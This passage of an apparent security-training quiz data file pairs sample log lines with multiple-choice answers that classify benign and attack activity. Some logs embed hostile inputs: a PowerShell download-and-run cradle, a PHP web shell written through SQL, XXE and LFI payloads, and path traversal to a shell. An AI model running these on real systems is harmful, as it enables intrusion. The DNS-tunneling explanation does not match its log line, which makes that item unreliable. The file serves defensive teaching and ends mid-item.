      log: `172.16.0.10 - - [20/Dec/2026:10:05:19 +0000] "GET /assets/app.8f92a1.js HTTP/1.1" 304 0 "https://company.com" "Mozilla/5.0"`,
      options: [
        "Routine browser cached JS asset check (304)",
        "Supply-chain malicious JavaScript injection",
        "Automated web directory brute-force scan",
        "Server-Side Request Forgery internal probe"
      ],
      answer: "Routine browser cached JS asset check (304)",
      why: "HTTP 304 (Not Modified) for a hashed frontend JS bundle is routine browser caching."
    },
    {
      source: "Windows Security Event Log (ID 4698)",
      log: `EventID=4698 | SubjectUserName=CORP\\j.miller | TaskName=\\Microsoft\\Windows\\Maintenance\\WinSAT_Svc | Command=rundll32.exe C:\\ProgramData\\update.dll,DllMain`,
      options: [
        "Malicious scheduled task masquerading as OS task",
        "Legitimate Windows Experience Index benchmark",
        "Routine Microsoft Outlook PST archive cleanup",
        "Standard corporate VPN split-tunnel route add"
      ],
      answer: "Malicious scheduled task masquerading as OS task",
      why: "Creating a scheduled task pointing to a DLL in 'C:\\ProgramData' under a fake Windows Maintenance path is classic persistence."
    },
    {
      source: "RADIUS / VPN Auth Log",
      log: `user=sarah.chen src_ip=73.140.22.101 location="Charlotte, NC" mfa=PUSH_APPROVED device_compliance=COMPLIANT status=SUCCESS`,
      options: [
        "Routine compliant remote employee VPN logon",
        "Impossible travel stolen credential intrusion",
        "MFA push bombing social engineering fatigue",
        "Unmanaged rogue personal device policy bypass"
      ],
      answer: "Routine compliant remote employee VPN logon",
      why: "Single successful MFA login from an expected US residential IP on a compliant corporate device."
    },
    {
      source: "Apache Error / Access Log",
      log: `192.0.2.88 - - [20/Dec/2026:22:41:09 +0000] "POST /cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh HTTP/1.1" 200 104 "-" "curl/7.88.1"`,
      options: [
        "Apache path traversal RCE exploit (CVE-2021-41773)",
        "Routine web contact form CGI POST submission",
        "Valid Let's Encrypt TLS certificate renewal",
        "Automated search engine XML sitemap crawler"
      ],
      answer: "Apache path traversal RCE exploit (CVE-2021-41773)",
      why: "URL-encoded '.%2e/' sequences reaching '/bin/sh' with HTTP 200 indicates successful Apache path traversal RCE."
    },
    {
      source: "Sysmon Event ID 11 (FileCreate)",
      log: `Image=C:\\Windows\\System32\\spoolsv.exe | TargetFilename=C:\\Windows\\System32\\spool\\drivers\\x64\\3\\evil_driver.dll`,
      options: [
        "PrintNightmare exploit dropping malicious DLL",
        "Routine HP network laser printer driver setup",
        "Scheduled Windows Defender signature update",
        "Microsoft Edge browser PDF print spool preview"
      ],
      answer: "PrintNightmare exploit dropping malicious DLL",
      why: "The Print Spooler service ('spoolsv.exe') writing an unsigned/suspicious DLL into the spool drivers directory is the PrintNightmare exploit signature."
    },
    {
      source: "Linux /var/log/secure",
      log: `Dec 20 14:02:11 prod-web01 sudo: pam_unix(sudo:session): session opened for user root by deploy(uid=1001) COMMAND=/usr/bin/systemctl reload nginx`,
      options: [
        "Routine authorized Nginx configuration reload",
        "Unauthorized sudoers root privilege escalation",
        "Malicious kernel rootkit module injection",
        "External SSH password brute-force compromise"
      ],
      answer: "Routine authorized Nginx configuration reload",
      why: "The 'deploy' user running 'systemctl reload nginx' via sudo is standard web server deployment activity."
    },
    {
      source: "Zeek HTTP Log",
      log: `id.orig_h=10.30.11.5 id.resp_h=93.184.216.34 method=POST uri=/gate.php user_agent="Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)" request_body_len=48210`,
      options: [
        "Malware C2 exfiltration using spoofed IE6 UA",
        "Routine Windows 11 Edge browser update sync",
        "Legitimate Zoom client diagnostic upload",
        "Automated NTP network clock synchronization"
      ],
      answer: "Malware C2 exfiltration using spoofed IE6 UA",
      why: "Hardcoded legacy Internet Explorer 6 (Windows XP) user-agents posting large payloads to '/gate.php' are classic trojan/stealer C2 patterns."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=CreateAccessKey | userIdentity.userName=admin-ops | requestParameters.userName=backup-svc | sourceIPAddress=10.0.4.22`,
      options: [
        "IAM persistence creating keys on another user",
        "Routine EC2 virtual machine instance reboot",
        "Enabling static website hosting on S3 bucket",
        "Scheduled CloudWatch billing metric alarm"
      ],
      answer: "IAM persistence creating keys on another user",
      why: "Creating new programmatic access keys on an existing service user ('backup-svc') grants persistent API access if discovered late."
    },
    {
      source: "Windows Security Event Log (ID 4740)",
      log: `EventID=4740 | TargetUserName=m.davis | CallerComputerName=DC01 | Message="A user account was locked out."`,
      options: [
        "Active Directory account lockout from bad logins",
        "New rogue Domain Admin user account created",
        "Windows Defender Firewall service disabled",
        "BitLocker full-disk volume decryption started"
      ],
      answer: "Active Directory account lockout from bad logins",
      why: "Event ID 4740 is generated whenever an Active Directory account exceeds failed login thresholds and locks out."
    },
    {
      source: "Firewall NAT / Egress Log",
      log: `SRC=10.10.2.55 DST=17.253.144.10 PROTO=UDP SPT=51820 DPT=123 ACTION=ALLOW BYTES=96`,
      options: [
        "Routine outbound UDP NTP clock synchronization",
        "Covert outbound DNS data tunneling session",
        "External Remote Desktop brute-force attempt",
        "Internal SMB worm network propagation sweep"
      ],
      answer: "Routine outbound UDP NTP clock synchronization",
      why: "A 96-byte UDP exchange to port 123 (Apple time server IP range) is standard clock synchronization."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=104.21.44.12 method=GET uri=/api/fetch?url=http://169.254.169 status=403`,
      options: [
        "Blocked SSRF probe targeting AWS metadata IP",
        "Routine load balancer health check request",
        "Reflected Cross-Site Scripting script payload",
        "Valid OAuth 2.0 access token refresh call"
      ],
      answer: "Blocked SSRF probe targeting AWS metadata IP",
      why: "Passing 'http://169.254.169...' in a URL parameter is an explicit attempt to steal AWS IAM role credentials via SSRF."
    },
    {
      source: "Sysmon Event ID 3 (NetworkConnect)",
      log: `Image=C:\\Windows\\System32\\notepad.exe | Protocol=tcp | SourceIp=10.15.8.21 | DestinationIp=185.199.108.153 | DestinationPort=443`,
      options: [
        "Process injection causing notepad outbound C2",
        "Routine Notepad auto-save to local hard drive",
        "Windows Calculator live currency rate lookup",
        "Standard network laser printer status check"
      ],
      answer: "Process injection causing notepad outbound C2",
      why: "Windows 'notepad.exe' has no built-in networking features; outbound HTTPS connections from notepad indicate injected shellcode."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 08:15:02 jump01 sshd[8821]: Accepted keyboard-interactive/pam for alex from 10.1.0.12 port 60122 ssh2`,
      options: [
        "Routine authenticated SSH jump-host logon",
        "Anonymous FTP bounce port scanning attack",
        "Linux kernel stack buffer overflow exploit",
        "Unauthenticated cleartext Telnet login"
      ],
      answer: "Routine authenticated SSH jump-host logon",
      why: "Standard PAM-authenticated SSH login from an internal management IP."
    },
    {
      source: "MySQL General Query Log",
      log: `2026-12-20T17:09:44.102Z 91 Query SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/shell.php'`,
      options: [
        "SQL Injection writing PHP web shell to disk",
        "Routine database schema version migration",
        "Scheduled CSV sales report file export job",
        "Automated database table index optimization"
      ],
      answer: "SQL Injection writing PHP web shell to disk",
      why: "Using MySQL 'INTO OUTFILE' to drop PHP 'system()' code inside '/var/www/html/' achieves remote code execution."
    },
    {
      source: "Windows Security Event Log (ID 4688)",
      log: `EventID=4688 | NewProcessName=C:\\Windows\\System32\\whoami.exe | ParentProcessName=C:\\xampp\\apache\\bin\\httpd.exe | CommandLine=whoami /all`,
      options: [
        "Web shell post-exploitation user enumeration",
        "Routine Apache HTTP worker thread startup",
        "Scheduled Windows Update prerequisite check",
        "Employee opening local Windows Task Manager"
      ],
      answer: "Web shell post-exploitation user enumeration",
      why: "Apache ('httpd.exe') spawning 'whoami /all' is a classic indicator that an attacker has RCE on the web server."
    },
    {
      source: "DHCP Server Log",
      log: `Dec 20 09:04:12 dhcp01 dhcpd: DHCPACK on 10.20.14.118 to 3c:22:fb:91:04:aa (MacBook-Pro-Sales) via eth0`,
      options: [
        "Routine corporate laptop DHCP lease renewal",
        "Rogue DHCP IP pool starvation DoS attack",
        "Local VLAN ARP cache poisoning interception",
        "Switch MAC table flooding failover crash"
      ],
      answer: "Routine corporate laptop DHCP lease renewal",
      why: "Single DHCPACK assigning an internal IP to a corporate MacBook is normal network operation."
    },
    {
      source: "Azure AD / Entra ID Sign-In Log",
      log: `User=cfo@company.com App="Microsoft Office 365" ClientApp="Legacy IMAP4" ConditionalAccess=Failure Status=50076 (MFA Required)`,
      options: [
        "Blocked legacy IMAP4 password spray attempt",
        "Routine Outlook desktop client sign-in sync",
        "Successful SharePoint document library sync",
        "Automated password expiration reminder email"
      ],
      answer: "Blocked legacy IMAP4 password spray attempt",
      why: "Attackers target legacy protocols like IMAP4 because they don't support modern MFA prompts; Conditional Access blocked it."
    },
    {
      source: "Zeek SSL/TLS Log",
      log: `id.orig_h=10.10.9.33 id.resp_h=198.51.100.201 server_name=update-win-defender-cdn.xyz subject=CN=localhost issuer=CN=localhost`,
      options: [
        "Self-signed TLS cert on fake .xyz C2 domain",
        "Official Microsoft Windows Update CDN traffic",
        "Routine DigiCert wildcard certificate check",
        "Internal intranet load balancer health probe"
      ],
      answer: "Self-signed TLS cert on fake .xyz C2 domain",
      why: "A self-signed certificate ('CN=localhost') masquerading as Windows Defender on a '.xyz' domain is classic C2 infrastructure."
    },
    {
      source: "Linux auditd Log",
      log: `type=PATH msg=audit(1734735001.90:1102): item=0 name="/etc/shadow" inode=262148 mode=0100640 ouid=0 ogid=42 syscall=257 comm="cat" uid=1004`,
      options: [
        "Non-root user trying to read /etc/shadow hashes",
        "Routine user updating personal SSH keypair",
        "Linux systemd boot service initialization",
        "Scheduled apt package repository cache sync"
      ],
      answer: "Non-root user trying to read /etc/shadow hashes",
      why: "A regular user (uid=1004) invoking 'cat' on '/etc/shadow' indicates credential harvesting enumeration."
    },
    {
      source: "Kubernetes Pod Log",
      log: `2026-12-20T13:45:00Z INFO [payment-service] Processed transaction tx_991820 status=APPROVED latency=42ms`,
      options: [
        "Routine microservice payment transaction log",
        "Container escape kernel syscall violation",
        "Cryptominer connecting to Stratum pool port",
        "API gateway DDoS rate-limit exhaustion"
      ],
      answer: "Routine microservice payment transaction log",
      why: "Standard microservice INFO log recording a normal 42ms payment approval."
    },
    {
      source: "Windows Security Event Log (ID 4728)",
      log: `EventID=4728 | SubjectUserName=CORP\\svc_web | MemberName=CN=temp_user,CN=Users,DC=corp,DC=local | TargetUserName=Domain Admins`,
      options: [
        "Unauthorized escalation to Domain Admins group",
        "Routine helpdesk network printer group add",
        "Workstation joining domain during OS imaging",
        "User updating Active Directory display name"
      ],
      answer: "Unauthorized escalation to Domain Admins group",
      why: "Event ID 4728 logs a user being added to a security-enabled global group—adding a temp user to 'Domain Admins' is critical."
    },
    {
      source: "DNS Query Log",
      log: `client=10.22.5.19 query=attacker-ns.com type=NULL`,
      options: [
        "Hex-encoded DNS tunneling data exfiltration",
        "Routine reverse PTR IP address DNS lookup",
        "Standard global CDN Geo-DNS traffic routing",
        "Local mDNS Chromecast device discovery query"
      ],
      answer: "Hex-encoded DNS tunneling data exfiltration",
      why: "Long hex-encoded subdomains ('4a7866...') paired with uncommon NULL DNS record queries indicate DNS tunneling."
    },
    {
      source: "Apache Access Log",
      log: `66.249.66.1 - - [20/Dec/2026:11:12:40 +0000] "GET /robots.txt HTTP/1.1" 200 128 "-" "Mozilla/5.0 (compatible; Googlebot/2.1; +http://google.com)"`,
      options: [
        "Routine Googlebot search indexing crawl",
        "Aggressive SQLMap automated database dump",
        "Directory path traversal file disclosure",
        "WordPress XML-RPC DDoS amplification flood"
      ],
      answer: "Routine Googlebot search indexing crawl",
      why: "Verified Googlebot IP range (66.249.66.x) requesting '/robots.txt' is standard web indexing."
    }
     ,{
      source: "Sysmon Event ID 10 (ProcessAccess)",
      log: `SourceImage=C:\\Users\\Public\\mimikatz.exe | TargetImage=C:\\Windows\\System32\\lsass.exe | GrantedAccess=0x1010`,
      options: [
        "LSASS memory credential dumping via Mimikatz",
        "Routine Windows Task Manager process refresh",
        "Scheduled Windows Defender real-time scan",
        "Microsoft Teams audio device check routine"
      ],
      answer: "LSASS memory credential dumping via Mimikatz",
      why: "Sysmon Event 10 showing a binary in C:\\Users\\Public opening LSASS with PROCESS_VM_READ (0x1010) is definitive credential dumping."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=ConsoleLogin | userIdentity.userName=root | responseElements.ConsoleLogin=Success | additionalEventData.MFAUsed=No | sourceIPAddress=41.203.72.19`,
      options: [
        "AWS root account console logon without MFA",
        "Routine EC2 Auto Scaling IAM role assumption",
        "Scheduled S3 cross-region replication sync",
        "Automated AWS Lambda cron function trigger"
      ],
      answer: "AWS root account console logon without MFA",
      why: "Any root account console login, especially without MFA, is a critical security incident."
    },
    {
      source: "Firewall Traffic Log",
      log: `SRC=203.0.113.99 DST=10.0.1.50 PROTO=TCP SPT=41002 DPT=22,23,80,443,445,3389,8080 ACTION=DROP (7 ports in 0.1s)`,
      options: [
        "Blocked external perimeter TCP port scan sweep",
        "Routine encrypted HTTPS video streaming session",
        "Internal Active Directory domain replication",
        "Authorized site-to-site IPsec VPN tunnel sync"
      ],
      answer: "Blocked external perimeter TCP port scan sweep",
      why: "Rapid sequential SYN probes across common service ports within 100ms is an automated Nmap/Masscan port scan."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 16:50:11 web02 useradd[19204]: new user: name=support_svc, UID=0, GID=0, home=/tmp/.sys, shell=/bin/bash`,
      options: [
        "Rogue root-equivalent UID 0 backdoor account",
        "Routine package installation service account",
        "Scheduled SSH host key regeneration routine",
        "Standard system cron log archive cleanup job"
      ],
      answer: "Rogue root-equivalent UID 0 backdoor account",
      why: "Creating a user with UID=0 (root privileges) and a hidden home directory '/tmp/.sys' is a backdoor account."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=89.248.165.40 method=POST uri=/api/xml body="<!DOCTYPE foo [<!ENTITY xxe SYSTEM 'file:///etc/passwd'>]><user>&xxe;</user>"`,
      options: [
        "XML External Entity (XXE) local file disclosure",
        "Routine SOAP customer address validation call",
        "Cross-Site Request Forgery state-changing POST",
        "Valid GraphQL schema introspection API query"
      ],
      answer: "XML External Entity (XXE) local file disclosure",
      why: "Defining an external SYSTEM entity pointing to 'file:///etc/passwd' is an XXE exploit payload."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=svc_backup | LogonType=10 | SourceNetworkAddress=185.156.73.54 | WorkstationName=WIN-ATTACKER`,
      options: [
        "Suspicious external RDP logon as service user",
        "Routine local interactive office desk logon",
        "Scheduled Windows Print Spooler service start",
        "Standard Group Policy background refresh task"
      ],
      answer: "Suspicious external RDP logon as service user",
      why: "LogonType 10 is RemoteInteractive (RDP); service accounts should never log in interactively over RDP from external IPs."
    },
    {
      source: "GitHub Audit Log",
      log: `action=repo.access | actor=dev_contractor | repo=company/core-backend | visibility_from=private | visibility_to=public`,
      options: [
        "Private source code repository made public",
        "Routine engineering pull request code merge",
        "Automated Dependabot vulnerability patch PR",
        "Scheduled GitHub Actions build cache cleanup"
      ],
      answer: "Private source code repository made public",
      why: "Changing an internal private repository's visibility to 'public' exposes source code and commit history to the internet."
    },
    {
      source: "Proxy / Web Gateway Log",
      log: `user=k.patel src=10.14.2.88 method=CONNECT dst=githubusercontent.com status=200 bytes_in=14200 bytes_out=1200`,
      options: [
        "Routine developer HTTPS fetch from GitHub Raw",
        "Inbound SMB ransomware network worm propagation",
        "Local VLAN ARP spoofing broadcast flood attack",
        "Unauthorized kernel rootkit privilege escalation"
      ],
      answer: "Routine developer HTTPS fetch from GitHub Raw",
      why: "Standard outbound HTTPS CONNECT tunnel to GitHub's raw content domain."
    },
    {
      source: "Windows PowerShell Operational Log (ID 4104)",
      log: `EventID=4104 | ScriptBlockText="IEX (New-Object Net.WebClient).DownloadString('http://198.51.100')"`,
      options: [
        "Fileless PowerShell cradle running remote script",
        "Routine Windows Defender signature update job",
        "Standard Active Directory password policy check",
        "Automated Exchange mailbox storage quota report"
      ],
      answer: "Fileless PowerShell cradle running remote script",
      why: "'IEX (New-Object Net.WebClient).DownloadString(...)' fetches and executes malicious PowerShell scripts directly in RAM."
    },
    {
      source: "Postfix Mail Server Log",
      log: `Dec 20 12:14:33 mail01 postfix/smtp[5512]: 8A91B20041: to=<user@partner.org>, relay=mx.partner.org[192.0.2.40]:25, status=sent (250 2.0.0 Ok: queued)`,
      options: [
        "Routine outbound SMTP email delivery (250 Ok)",
        "Unauthenticated open mail relay spam flood",
        "Inbound spear-phishing malware attachment drop",
        "SMTP mail daemon stack buffer overflow crash"
      ],
      answer: "Routine outbound SMTP email delivery (250 Ok)",
      why: "Standard Postfix log showing a single outbound email accepted with SMTP 250 Ok."
    },
    {
      source: "AWS GuardDuty Finding",
      log: `Type: CryptoCurrency:EC2/BitcoinTool.B!DNS | InstanceId: i-0a1b2c3d4e5f67890 | Query: supportxmr.com`,
      options: [
        "Cryptojacking malware querying Monero mining pool",
        "Routine AWS Route53 external DNS health check",
        "Scheduled S3 cross-region bucket replication",
        "Automated EC2 Spot instance termination notice"
      ],
      answer: "Cryptojacking malware querying Monero mining pool",
      why: "An EC2 instance resolving 'supportxmr.com' indicates unauthorized Monero cryptocurrency mining malware."
    },
    {
      source: "Suricata IDS Alert",
      log: `[**] [1:2010935:3] ET SCAN Suspicious inbound to MSSQL port 1433 [**] {TCP} 45.148.10.22:55190 -> 203.0.113.10:1433`,
      options: [
        "External scanner probing for exposed MSSQL 1433",
        "Routine internal web-to-database SQL query",
        "Authoritative secondary DNS zone transfer sync",
        "Valid encrypted HTTPS TLS 1.3 client handshake"
      ],
      answer: "External scanner probing for exposed MSSQL 1433",
      why: "External IP probing TCP port 1433 on your perimeter IP looking for internet-exposed MSSQL instances."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 19:02:44 app04 sudo: www-data : user NOT in sudoers ; TTY=pts/0 ; PWD=/var/www/html ; USER=root ; COMMAND=/bin/sh`,
      options: [
        "Compromised web user attempting sudo root shell",
        "Routine Linux system administrator maintenance",
        "Scheduled Nginx web worker configuration reload",
        "Automated nightly database backup cron script"
      ],
      answer: "Compromised web user attempting sudo root shell",
      why: "The web server user 'www-data' trying to run 'sudo /bin/sh' means an attacker got a shell on the web app and is testing sudo permissions."
    },
    {
      source: "Windows Security Event Log (ID 4697)",
      log: `EventID=4697 | ServiceName=PSEXESVC | ServiceFileName=%SystemRoot%\\PSEXESVC.exe | SubjectUserName=CORP\\compromised_admin`,
      options: [
        "Lateral movement remote execution via PsExec",
        "Routine Windows Print Spooler service startup",
        "Local workstation audio driver initialization",
        "Scheduled Windows Update Orchestrator service"
      ],
      answer: "Lateral movement remote execution via PsExec",
      why: "Event ID 4697 logs a new service installation; 'PSEXESVC' is the signature service created when running PsExec remotely."
    },
    {
      source: "Nginx Access Log",
      log: `10.0.5.12 - - [20/Dec/2026:14:30:00 +0000] "POST /api/v1/auth/refresh HTTP/1.1" 200 412 "-" "MobileApp/3.2.1 (iOS 19.1)"`,
      options: [
        "Routine mobile app OAuth access token refresh",
        "Automated credential stuffing botnet attack",
        "Server-Side Template Injection RCE exploit",
        "Directory path traversal system file download"
      ],
      answer: "Routine mobile app OAuth access token refresh",
      why: "Standard authenticated mobile client refreshing an access token with HTTP 200."
    },
    {
      source: "Zeek Conn Log",
      log: `id.orig_h=10.20.30.40 id.resp_h=185.234.219.11 id.resp_p=8080 proto=tcp duration=3600.02 orig_bytes=842109440 resp_bytes=12040`,
      options: [
        "Sustained 1-hour 842 MB outbound exfiltration",
        "Routine employee web page asset download",
        "Standard single-packet UDP DNS name lookup",
        "Automated NTP network clock synchronization"
      ],
      answer: "Sustained 1-hour 842 MB outbound exfiltration",
      why: "Massive asymmetric outbound byte count ('orig_bytes=842MB' vs 'resp_bytes=12KB') over a long session indicates data exfiltration."
    },
    {
      source: "Windows Security Event Log (ID 5145)",
      log: `EventID=5145 | ShareName=\\\\*\\ADMIN$ | RelativeTargetName=beacon.exe | SubjectUserName=CORP\\j.doe | SourceAddress=10.12.9.81`,
      options: [
        "Lateral movement staging malware on ADMIN$ share",
        "Routine user opening shared Word file on server",
        "Scheduled Windows Defender cloud signature sync",
        "Automated network laser printer driver download"
      ],
      answer: "Lateral movement staging malware on ADMIN$ share",
      why: "Writing an executable ('beacon.exe') to the hidden administrative share 'ADMIN$' is classic lateral movement."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=PutBucketPublicAccessBlock | requestParameters.PublicAccessBlockConfiguration={"BlockPublicAcls":true,"BlockPublicPolicy":true}`,
      options: [
        "Benign hardening enabling S3 Public Access Block",
        "Attacker exposing private S3 bucket to public",
        "Ransomware deleting S3 object version history",
        "Unauthorized IAM privilege escalation policy"
      ],
      answer: "Benign hardening enabling S3 Public Access Block",
      why: "Setting 'BlockPublicAcls: true' and 'BlockPublicPolicy: true' is a defensive security action locking down an S3 bucket."
    },
    {
      source: "Apache Access Log",
      log: `94.102.61.18 - - [20/Dec/2026:05:19:22 +0000] "GET /index.php?page=php://filter/convert.base64-encode/resource=config.php HTTP/1.1" 200 3410`,
      options: [
        "LFI using PHP filter wrapper to steal config",
        "Routine frontend CSS stylesheet asset request",
        "Valid user profile avatar image upload event",
        "Standard search engine XML sitemap fetch"
      ],
      answer: "LFI using PHP filter wrapper to steal config",
      why: "Using 'php://filter/convert.base64-encode/resource=config.php' tricks vulnerable PHP apps into outputting base64-encoded database credentials."
    },
    {
      source: "Sysmon Event ID 13 (RegistryEvent)",
      log: `TargetObject=HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest\\UseLogonCredential | Details=DWORD (0x00000001)`,
      options: [
        "Enabling WDigest cleartext password caching",
        "Enabling BitLocker TPM full-disk encryption",
        "Disabling legacy SMBv1 network file protocol",
        "Configuring Windows Update active reboot hours"
      ],
      answer: "Enabling WDigest cleartext password caching",
      why: "Setting 'UseLogonCredential=1' forces Windows to store plaintext passwords in memory so Mimikatz can extract them."
    },
    {
      source: "Kubernetes API Server Log",
      log: `verb=get resource=secrets namespace=production user=system:serviceaccount:frontend:default responseStatus=403`,
      options: [
        "RBAC blocked frontend pod reading prod Secrets",
        "Routine Ingress controller TLS cert handshake",
        "Successful Horizontal Pod Autoscaler scale-up",
        "Scheduled container node disk garbage cleanup"
      ],
      answer: "RBAC blocked frontend pod reading prod Secrets",
      why: "A frontend pod trying to list/get Secrets in the 'production' namespace (blocked with 403) signals post-compromise enumeration."
    },
    {
      source: "Linux /var/log/auth.log",
      log: `Dec 20 10:11:05 db02 sshd[4410]: pam_unix(sshd:session): session closed for user backup_bot`,
      options: [
        "Routine automated SSH session termination",
        "Linux SSH daemon segmentation fault crash",
        "Active outbound interactive reverse shell",
        "Brute-force PAM account lockout enforcement"
      ],
      answer: "Routine automated SSH session termination",
      why: "Routine log entry recording an automated backup account cleanly closing its SSH session."
    },
    {
      source: "Web Application Firewall (WAF)",
      log: `client_ip=185.191.171.9 method=GET uri=/search?q={{7*7}} response_body_snippet="Results for: 49"`,
      options: [
        "Successful Server-Side Template Injection probe",
        "Routine user arithmetic calculator web search",
        "Blocked UNION-based SQL Injection query probe",
        "Valid REST API JSON search response payload"
      ],
      answer: "Successful Server-Side Template Injection probe",
      why: "The server evaluating '{{7*7}}' into '49' proves user input is being executed by the backend template engine."
    },
    {
      source: "Windows Security Event Log (ID 4776)",
      log: `EventID=4776 | PackageName=MICROSOFT_AUTHENTICATION_PACKAGE_V1_0 | TargetUserName=admin | SourceWorkstation=KALI-VM | ErrorCode=0xC000006A`,
      options: [
        "NTLM logon failure from suspicious KALI-VM host",
        "Routine Domain Controller Group Policy sync",
        "Successful hardware SmartCard MFA sign-in",
        "Scheduled BitLocker recovery key rotation job"
      ],
      answer: "NTLM logon failure from suspicious KALI-VM host",
      why: "Event ID 4776 with status 0xC000006A (bad password) originating from a workstation named 'KALI-VM' indicates active password guessing."
    },
    {
      source: "DNS Resolver Log",
      log: `client=10.18.1.44 query=digicert.com type=A response=93.184.220.29`,
      options: [
        "Routine TLS certificate revocation OCSP check",
        "Malware Domain Generation Algorithm C2 beacon",
        "Volumetric DNS amplification reflection flood",
        "Unauthorized authoritative DNS zone transfer"
      ],
      answer: "Routine TLS certificate revocation OCSP check",
      why: "Browsers and operating systems routinely query 'digicert.com' to verify TLS certificates aren't revoked."
    },
    {
      source: "Firewall Egress Log",
      log: `SRC=10.50.1.12 DST=198.51.100.230 PROTO=TCP SPT=51200 DPT=3333 ACTION=ALLOW BYTES=9840`,
      options: [
        "Cryptominer connecting to Stratum port 3333",
        "Routine encrypted HTTPS web browser session",
        "Internal Active Directory Kerberos ticket sync",
        "Automated NTP network clock synchronization"
      ],
      answer: "Cryptominer connecting to Stratum port 3333",
      why: "TCP port 3333 is the standard Stratum protocol port used by unauthorized crypto-miners."
    },
    {
      source: "AWS CloudTrail",
      log: `eventName=AuthorizeSecurityGroupIngress | requestParameters.ipPermissions={"fromPort":22,"toPort":22,"ipProtocol":"tcp","ipRanges":["0.0.0.0/0"]}`,
      options: [
        "Security group exposing SSH port 22 to internet",
        "Routine internal load balancer health check",
        "Enabling CloudFront HTTPS redirect enforcement",
        "Closing unused perimeter firewall ingress ports"
      ],
      answer: "Security group exposing SSH port 22 to internet",
      why: "Adding an ingress rule allowing '0.0.0.0/0' on TCP port 22 opens SSH administration directly to the public internet."
    },
    {
      source: "Sysmon Event ID 7 (ImageLoaded)",
      log: `Image=C:\\Program Files\\VendorApp\\app.exe | ImageLoaded=C:\\Program Files\\VendorApp\\version.dll | Signed=false`,
      options: [
        "DLL search-order hijacking loading unsigned DLL",
        "Routine signed Microsoft Windows Update patch",
        "Standard Windows Print Spooler initialization",
        "Automated Chrome browser extension background sync"
      ],
      answer: "DLL search-order hijacking loading unsigned DLL",
      why: "An unsigned 'version.dll' loaded from an application folder instead of System32 is a classic DLL side-loading technique."
    },
    {
      source: "Nginx Access Log",
      log: `10.0.2.15 - - [20/Dec/2026:13:00:01 +0000] "GET /metrics HTTP/1.1" 200 18420 "-" "Prometheus/2.51.0"`,
      options: [
        "Routine Prometheus monitoring metrics scrape",
        "Automated Nikto web vulnerability scan sweep",
        "Boolean-based SQL Injection database table dump",
        "Slowloris HTTP connection exhaustion DoS attack"
      ],
      answer: "Routine Prometheus monitoring metrics scrape",
      why: "Internal monitoring server ('Prometheus/2.51.0') scraping '/metrics' is routine observability telemetry."
    },
    {
      source: "Windows Security Event Log (ID 4722)",
      log: `EventID=4722 | TargetUserName=Guest | SubjectUserName=CORP\\iis_svc | Message="A user account was enabled."`,
      options: [
        "Suspicious enabling of built-in Guest account",
        "Routine helpdesk employee password reset",
        "Scheduled workstation reboot after OS patching",
        "New BitLocker full-disk encryption PIN setup"
      ],
      answer: "Suspicious enabling of built-in Guest account",
      why: "Event ID 4722 logs an account being enabled; re-enabling the built-in Guest account via a web service account is a persistence tactic."
    },
    {
      source: "Linux auditd Log",
      log: `type=SYSCALL msg=audit(1734739910.44:2210): comm="chmod" a0="4755" a1="/tmp/.hidden_bash" uid=0`,
      options: [
        "Setting SUID bit on hidden binary for root",
        "Routine scheduled system logrotate cleanup",
        "Standard apt package manager cache maintenance",
        "Authorized systemd web service config reload"
      ],
      answer: "Setting SUID bit on hidden binary for root",
      why: "Running 'chmod 4755' sets the SUID bit so any low-privilege user running '/tmp/.hidden_bash' executes it as root."
    },
    {
      source: "Okta System Log",
      log: `eventType=user.mfa.factor.activate | actor=j.smith@company.com | target=SMS_FACTOR | client.ipAddress=185.220.101.99 | outcome=SUCCESS`,
      options: [
        "Attacker enrolling rogue MFA factor via Tor IP",
        "Routine password expiration reminder notice",
        "Standard employee SSO application tile click",
        "Automated HR offboarding account suspension"
      ],
      answer: "Attacker enrolling rogue MFA factor via Tor IP",
      why: "Once attackers phish a password, they immediately enroll their own MFA device to lock in persistent access."
    },
    {
      source: "DHCP / ARP Switch Security Log",
      log: `%SW_DAI-4-DHCP_SNOOPING_DENY: 1 Invalid ARPs (Req) on Gi1/0/14, vlan 10.([000c.29aa.11bb/10.10.10.1])`,
      options: [
        "DAI blocked ARP spoofing impersonating gateway",
        "Routine enterprise wireless AP roaming handover",
        "Scheduled Spanning Tree topology convergence",
        "Valid IPv6 Neighbor Discovery router solicit"
      ],
      answer: "DAI blocked ARP spoofing impersonating gateway",
      why: "A host on port Gi1/0/14 claiming to own the gateway IP (10.10.10.1) is an active ARP spoofing / MitM attempt."
    },
    {
      source: "Apache Access Log",
      log: `198.51.100.71 - - [20/Dec/2026:21:14:09 +0000] "POST /vendor/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1" 200 84`,
      options: [
        "Exploitation of exposed PHPUnit RCE vulnerability",
        "Routine Composer PHP package dependency check",
        "Valid user profile avatar image upload POST",
        "Automated search engine XML sitemap fetch"
      ],
      answer: "Exploitation of exposed PHPUnit RCE vulnerability",
      why: "HTTP 200 on POST requests to PHPUnit's 'eval-stdin.php' indicates arbitrary PHP code execution."
    },
    {
      source: "Windows Security Event Log (ID 4624)",
      log: `EventID=4624 | AccountName=ANONYMOUS LOGON | LogonType=3 | SourceNetworkAddress=10.10.5.91`,
      options: [
        "Null session anonymous SMB enumeration probe",
        "Routine interactive workstation desktop sign-in",
        "Scheduled Windows Update offline patch sync",
        "Authenticated Kerberos TGT ticket renewal"
      ],
      answer: "Null session anonymous SMB enumeration probe",
      why: "Network logons as 'ANONYMOUS LOGON' indicate tools like enum4linux or CrackMapExec probing SMB shares."
    },
    {
      source: "Cloudflare WAF Event",
      log: `action=managed_challenge rule="HTTP DDoS Attack Protection" requests_per_second=48200 target_uri="/api/v1/search"`,
      options: [
        "Layer 7 HTTP flood DDoS mitigated at edge",
